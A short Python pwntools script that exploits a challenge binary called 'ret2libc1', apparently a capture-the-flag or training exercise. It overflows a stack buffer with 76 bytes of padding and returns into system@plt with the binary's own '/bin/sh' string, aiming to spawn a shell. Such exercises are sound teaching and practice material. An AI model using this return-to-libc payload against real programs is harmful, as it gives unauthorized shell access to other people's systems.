#!/usr/bin/env python3
"""ret2libc1: call system@plt with the '/bin/sh' already in the binary."""

from pwn import p32
from common import prove, start

e, p = start("ret2libc1")
payload = b"A" * 76
payload += p32(e.plt["system"]) + p32(0xDEADBEEF) + p32(e.symbols["binsh"])
p.sendline(payload)
prove(p)
